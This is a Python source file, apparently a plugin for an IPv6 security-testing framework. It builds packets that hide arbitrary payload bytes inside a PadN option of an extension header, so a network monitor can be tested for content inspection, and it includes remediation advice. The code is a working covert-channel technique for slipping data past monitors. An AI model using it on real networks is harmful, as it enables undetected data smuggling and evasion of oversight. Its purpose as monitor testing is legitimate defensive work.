"""PadN covert channel (survey 2.6).

Root cause: the PadN option (RFC 8200) exists only to align a header; its payload bytes
are defined to be ignored by receivers. Nothing checks that they are zero, so a PadN in
a Hop-by-Hop or Destination Options header is a ready-made covert channel: arbitrary
bytes ride inside a field every compliant node skips over, invisible to flow logs that
only record the upper-layer protocol. This module embeds data in a PadN so a monitor can
be tested for extension-header content inspection.
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6, PadN

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class PadNCovert(AttackPlugin):
    id = "exthdr-padn-covert"
    name = "PadN covert channel"
    category = "exthdr"
    aliases = ("padn-covert", "padn")
    description = (
        "Smuggle arbitrary bytes inside a PadN option (in a Hop-by-Hop or Destination "
        "Options header) - a field receivers ignore but monitors rarely inspect."
    )
    survey_ref = "2.6"
    rfc_refs = ("RFC 8200 Sec 4.2",)
    efficacy = (
        "A covert channel, not a DoS: carries data only where the path forwards the option "
        "intact, and only evades monitors that do not inspect PadN; no host impact."
    )
    severity = "low"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("data", "payload bytes to smuggle inside the PadN option",
                         default="ptjanus6"),
            PluginOption("header", "carrier extension header", default="dstopt",
                         choices=["dstopt", "hbh"]),
            PluginOption("dst-mac", "explicit next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        dst = ctx.target_host("2001:db8::1")
        raw = ctx.opt("data", "ptjanus6")
        data = raw.encode() if isinstance(raw, str) else bytes(raw)
        opt = PadN(optdata=data)
        eh = wire.hop_by_hop([opt]) if ctx.opt("header", "dstopt") == "hbh" else wire.dest_opts([opt])

        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)
        return [eth / IPv6(src=src_ip, dst=dst) / eh / ICMPv6EchoRequest()]

    def remediation(self) -> str:
        return (
            "Inspect or strip extension-header option contents at security boundaries; "
            "alert on non-zero PadN payloads and on oversized option headers (RFC 7045)."
        )
